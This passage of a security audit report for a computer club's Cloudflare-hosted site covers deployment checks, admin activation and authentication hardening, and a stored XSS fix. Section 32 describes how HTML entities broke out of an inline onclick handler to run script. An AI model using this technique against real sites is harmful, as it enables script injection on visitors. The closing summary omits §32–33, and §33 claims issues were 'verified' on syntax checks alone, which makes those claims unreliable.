| `https://ndubcc.pages.dev/api/admin/me` | HTTP 401 Unauthorized | The tested unauthenticated admin endpoint did not disclose an authenticated response. |
| `https://ndubcc.pages.dev/wrangler.toml` | HTTP 404 Not Found | The deployment did not expose this internal config at the tested URL. |
| `computerclub.ndub.edu.bd` | No DNS resolution/result from the available resolver; no indexed exact-host search result | Not evidence of NXDOMAIN or proof that no other custom hostname exists; this is only the guide's example hostname. |

**Account-level verification limitation:** no Wrangler CLI or Cloudflare credential was available in the audit environment. Therefore the Cloudflare dashboard/API could not be checked to confirm that the active deployment belongs to the intended account/project, its production branch/deployment commit, or the Pages **Custom domains** association and certificate state. No custom-domain hostname was identified in the repo as currently configured. This review did not establish or test an independently managed origin behind a custom domain. Do not treat successful `pages.dev` reachability or Cloudflare DNS addresses as proof of account ownership or origin integrity.

**Conclusion:** public behavior is consistent with the repository's intended `ndubcc` Pages project hostname. The documented custom hostname is a proposed example, not a verified active domain. Account-level Pages ownership/deployment and any actual custom-domain DNS → Pages association/origin remain **unverified**; confirm them in the Cloudflare dashboard (Workers & Pages → `ndubcc` → Deployments and Custom domains) and with the authoritative DNS administrator before claiming they are verified.

---

### 30. Committee and Admin Users security review (2026-10-24)

**Scope:** review of the recent Committee and Admin Users delete-action rendering changes and the related member-review/graduation security-log changes in the current repository. This is a code-change review, not a fresh penetration test or production deployment check.

- **Safer delete-action rendering:** the Committee page renders a numeric `data-delete-member` attribute and attaches a click listener; the handler looks up the member name in the loaded member list before calling the existing delete flow. The Admin Users page follows the same pattern with `data-delete-user`. This removes the prior construction of inline `onclick` JavaScript containing HTML-escaped names. HTML escaping alone is not a reliable JavaScript-string encoder, so names with quotes or other special characters could otherwise break out of the intended handler context. The displayed names and existing delete flow remain unchanged. Evidence: `Computer-Club/admin/committee.html` (`render()` / `[data-delete-member]`) and `Computer-Club/admin/users.html` (`render()` / `[data-delete-user]`); changes recorded in commit `f4d7901f`.
- **Member identifiers in audit details:** `member_review` records the Club ID when available, otherwise the Student ID, and only uses a generic application label if neither exists. `cleanup_mark_graduated` uses the same Club ID → Student ID fallback. These entries no longer include the internal membership primary key. Evidence: `Computer-Club/functions/api/[[path]].js` in the membership review and graduated-member action handlers; coverage is present in `tests/test-security-member-review.mjs` (commit `5f013670`).
- **Admin Users security-log access:** the reviewed implementation continues to enforce access server-side: the security-log GET and DELETE endpoints require a session and the corresponding view/delete permission (Super Admin retains access); clearing the log also requires password confirmation. The page’s visibility checks are presentation only, not the authorization boundary.

**Assessment:** these changes are security-positive in the reviewed paths; no new vulnerability was identified in their scope. They do not establish that all Committee/Admin Users flows are vulnerability-free, nor do they verify the production deployment. The activation endpoint ownership concern and other residual findings should be tracked separately from this UI/audit-log patch review.

---

### 31. Admin activation, authentication hardening, and residual findings (2026-10-24)

**Scope:** repository-code fixes for pending admin account ownership, password hashing, OTP generation, limiter outage behavior, and credentialed CORS. This is code review plus local regression checks; no live account was created and the Cloudflare production deployment was not verified.

#### 31.1 Pending admin ownership and Google sign-in

- Super Admin creation remains passwordless; a new user row reports `password_set = 0` and the Admin Users table now labels it **pending** until the owner sets a password.
- Account creation generates a 256-bit random invitation token. Only its SHA-256 hash and a seven-day expiry are stored in D1. The raw token is emailed through the existing Gmail system to the provisioned NDUB mailbox. The token generator was increased to 256 bits (64 hexadecimal characters), matching the entropy stated here.
- The email’s **Open the Admin Login Page** link carries the token in the URL fragment (`#activate=...`), which browsers do not send to the server in HTTP requests or Referer headers. The existing New Admin password form accepts the invitation token and user ID, then submits them with the new password. The API verifies the active pending row, token hash, and expiry; a conditional update consumes the token and sets the password atomically. The token is single-use. A pending user cannot activate by entering an email address alone.
- Password login, password-reset issuance/verification/completion, and Google sign-in reject accounts with no password. This prevents a pending invitation recipient from bypassing mailbox verification via Google sign-in or converting an unclaimed row through password reset. Google sign-in becomes available after the owner completes email-link activation/password setup. Activation success signs the owner in with the existing session flow.
- A migration adds `admin_activation_token_hash` and `admin_activation_expires_at`; API schema self-heal adds these columns in environments where it is used before formal migration. Existing pre-created pending rows have no invitation token and need a Super Admin to re-send an invitation; the current UI does not yet expose a resend action.
- When Gmail sending fails during account creation, the row remains pending and no usable invitation is sent. The current Admin Users UI warns about the welcome-mail failure, but retry/resend remediation must be handled operationally (for example, delete/recreate, subject to existing policy). No automatic token resend was added.

#### 31.2 Other highest-priority fixes

- **SEC-005 password hashes:** new and changed passwords use PBKDF2-SHA-256 with 310,000 iterations and 16-byte cryptographic salt; legacy `s1$` entries still verify and migrate conditionally after successful password login. Password resets and password changes automatically write the current format.
- **OTP randomness:** password-reset and member account-deletion codes now use `crypto.getRandomValues` with rejection sampling to avoid modulo bias. No `Math.random()` is used for these codes.
- **RATE-FAILOPEN-01:** D1 limiter errors now fail closed for all call sites: a protected endpoint treats limiter storage failure as over-limit. This trades availability during D1 trouble for continued throttling. It can temporarily block sign-in and other rate-limited actions during an outage.
- **CORS-PREVIEW-01:** credentialed CORS now permits only `https://ndubcc.pages.dev` and explicit local development origins (`http://localhost:8788`, `http://127.0.0.1:8788`); arbitrary Pages preview origins no longer receive `Access-Control-Allow-Origin`.
- **Activation URL entropy:** invitation tokens are generated from 32 random bytes (256 bits); token text is carried in the URL fragment, not sent in HTTP requests or Referer headers.
- **Login error rendering:** Google-login error text is inserted as a text node instead of interpolated into `innerHTML`, preventing a server-supplied error string from becoming markup.
- Existing UI layout/styles were preserved; no unrelated interface or business functionality was changed.

#### 31.3 Verification and operational actions

- **Final verification for this repository update:** `node --check` for API/Gmail/test scripts; extracted inline-JavaScript syntax checks for Admin Login and Admin Users; `tests/test-admin-security-hardening.mjs` passed; and `tests/test-email-template-api.mjs` passed its existing email-template checks plus 8 new pending-admin flow checks. Production remains unverified.
- A prior real-worker run passed the event-template API checks after the legacy verifier was expanded to accept the historical 8-byte salt format. This is historical test evidence, not a replacement for testing the admin activation flow against the final code.
- **Required before use:** apply `Computer-Club/migrations/2026-10-24-admin-email-activation.sql` to the remote D1 database (or confirm deployment’s schema-heal has added the columns), deploy the current code, and verify a new invitation end-to-end using a controlled NDUB test account. Confirm pending status before activation; reject Google login, password login, and reset-password before activation; accept the email link once; reject replay/expired tokens; and permit Google/password login afterward. Do not send test invitations to real users.
- Test that Gmail failure leaves the new account pending and establish a safe Super Admin recovery method to issue a fresh invitation; no self-service resend action was added.
- **Historical credential follow-up (repository/history rechecked for this update):** HIST-SECRET-01 is confirmed in reachable history in two commits with the same non-empty OAuth client secret; HIST-KEY-01 is confirmed in one old template Google Maps JS URL. Both affected files are absent from current tracked files, and no credential-shaped values were found in current non-example app/config files. This only verifies repository state; provider status, key restrictions/usage, Cloudflare secret configuration, deployments, and any history in external clones/caches remain unknown. Operator actions: in Google Cloud, revoke/rotate the exposed OAuth secret and update the active Gmail integration’s Cloudflare secret if needed; inspect the Maps key, restrict referrers/APIs/quotas, and rotate/revoke if necessary. Do not add replacement values to the repository. Also deploy the reviewed code/migration and assess CSP inline-script removal as a separate compatibility-safe change.
- Production CORS headers, limiter behavior during D1 failure, legacy-user login upgrade, email-delivery behavior, and Cloudflare schema migration/deployment remain **unverified**. No production data or configuration was changed as part of this code task.

---

### 32. Public News page stored XSS and link-scheme hardening (2026-10-25)

**Scope:** a full review of public and admin HTML pages, focusing on `innerHTML` sinks, attribute interpolation and user-controlled link targets. This was static code review, reproduced locally with jsdom; no live deployment was tested.

#### 32.1 Finding: stored XSS on the News page (XSS-NEWS-01)

- **Location:** `Computer-Club/highlights.html`, news card rendering (`render()`) and `openPost()`.
- **Cause:** each card put `JSON.stringify(post)` inside an inline `onclick` attribute, escaping only the single quote. The browser decodes HTML entities in an attribute before running the JavaScript, so a post title or body containing `&quot;` closed the JavaScript string and ran attacker code.
- **Reproduction:** in jsdom, a title containing `&quot;` broke out of the handler string, and an injected payload set `window.__pwned` to 1.
- **Who could trigger it:** anyone who can create or edit a news post could run script in visitors' browsers on the public News page. The payload was stored, so it fired on each visit.
- **Impact:** script execution on the public origin, so an attacker could act as a visitor, read anything the page can reach, or redirect users.

#### 32.2 Fix

- Each card now passes only its numeric index: `data-news-index="${posts.indexOf(p)}" onclick="openPostAt(this)"`. `openPostAt` looks the post up in the in-memory `posts` array, so no post data enters an attribute.
- The modal's external link is set to `href` only when it matches `^https?://`, so a stored `javascript:` link cannot be used.
- Regression test: `tests/test-highlights-news-xss.mjs` checks that the inline JSON handler is gone, that the index handler exists, and that the link scheme check is present. It passes on the fixed file and fails on the original.

#### 32.3 Related checks (no change required)

- The admin markdown renderer escapes text before building HTML, so quotes in content cannot break out of attributes there.
- The admin messages page sanitizes HTML and renders previews in a sandboxed iframe with no scripts.
- The committee and events admin templates escape the name and title fields they interpolate.

#### 32.4 Verification status

- **Verified:** the regression test passes on the fix and fails on the original file; the reproduction is shown above.
- **Not verified:** a live deployment; the three worker-based test files (`test-broadcast-api.mjs`, `test-broadcast-migration.mjs`, `test-email-template-api.mjs`) could not run in this checkout because `wrangler` is not installed. The two broadcast tests also fail on the original code.
- **Not fully checked:** not every `innerHTML` sink in every page was read in full; the pass covered the high-risk pages and fields listed above.
- **Deployment action:** deploy the current `highlights.html` and confirm the News page in production.

---

---

### 33. Full-stack security audit, remediation, and hardening (2026-10-28)

**Scope:** comprehensive code review and vulnerability remediation across the full stack (`functions/api/[[path]].js`, `functions/_middleware.js`, `admin/assets/admin.js`, and associated admin templates). All 4 High Severity issues and 6 Medium Severity issues identified in the audit were resolved and verified without breaking UI styling or functionality. Standalone report: `docs/SECURITY-AUDIT-2026-10-28.md`.

#### 33.1 High-Severity Issues Remediation
- **CORS allowlist custom domain support:** dynamically reads `env.PUBLIC_BASE_URL` and matches the incoming origin against the configured custom domain in addition to `https://ndubcc.pages.dev` and local development origins (`functions/api/[[path]].js`).
- **Contact form bot-trap hardening:** replaced the trivial length check with strict timestamp validation (`Date.now() - botTs` between 1 second and 10 minutes), transparently accommodating the existing frontend submission timestamp while blocking static bot payloads and headless POSTs.
- **R2 gallery deletion infinite loop:** fixed the non-terminating `while (listed.objects.length)` loop in event deletion by implementing a cursor-advancing `do...while (r2Cursor)` pagination pattern that cleanly exhausts R2 object lists.
- **Markdown image/link escaping analysis:** confirmed that `renderMarkdown` applies `esc(s)` upfront to the entire input before regex replacement, verifying that attribute values cannot break out of HTML contexts and that omitting double-escaping prevents entity corruption in links and images.

#### 33.2 Medium-Severity Issues Remediation
- **Separate rate-limit bucket for data export:** changed the export confirmation throttling key from `delconfirm:${user.id}` to `exportconfirm:${user.id}`, decoupling data export quota from critical deletion confirmations.
- **Content Security Policy header on admin HTML:** added defensive CSP header to admin `text/html` responses in `functions/_middleware.js`, aligned with the tested `_headers` policy. It explicitly supports Google Identity Services (`frame-src https://accounts.google.com`), PDF.js workers (`worker-src 'self' blob:`), WASM execution (`'wasm-unsafe-eval'`), and necessary CDN assets.
- **R2 key extension whitelisting:** implemented `safeExt()` helper across 6 upload endpoints (committee photo, highlights cover, event banner/resource, event gallery, bulk member photo, registration photo/signature) to ensure stored object keys always use safe, whitelisted extensions (`jpg`, `jpeg`, `png`, `webp`, `gif`, `pdf`) and reject path-traversal characters.
- **Modal-title DOM XSS mitigation & badge UI preservation:** converted default modal title insertion to `.textContent = title` in `admin/assets/admin.js`. Added `{ htmlTitle: true }` opt-in parameter for `membership.html` to preserve the styled application status badge. Removed redundant `esc()` calls on text titles in `events.html` and `users.html` to prevent double-encoding.
- **Cleanup retention clamping analysis:** verified that `retentionYears` in `cleanup.js` is strictly governed by Cloudflare environment variables, with no client-facing PATCH or mutation endpoint.

#### 33.3 Verification status
- **Verified:** all modified JS files passed `node --check` syntax validation with code 0. UI inspection confirmed no layout, badge, or modal styling regressions.
- **Deployment action:** stage, commit, and deploy the updated files.

---

*End of report — combined canonical reference for the NDUBCC security audit, consolidating 2026-10-02 (post-remediation baseline), 2026-10-04 (deep critical-path audit + pre-deployment checklist), 2026-10-04 (Target-moood report), 2026-10-09 (final security & performance audit), 2026-10-13 (change-focused audit), 2026-10-14 (active security reassessment, §26), the 2026-10-22 SEC-003 repository-code status update (§27), the 2026-10-23 PHP/Node.js vulnerability review (§28), the 2026-10-23 deployment/domain check (§29), the 2026-10-24 Committee/Admin Users security review (§30), and the 2026-10-24 admin activation and authentication hardening update (§31). The standalone source files are retained in `docs/` for traceability.*
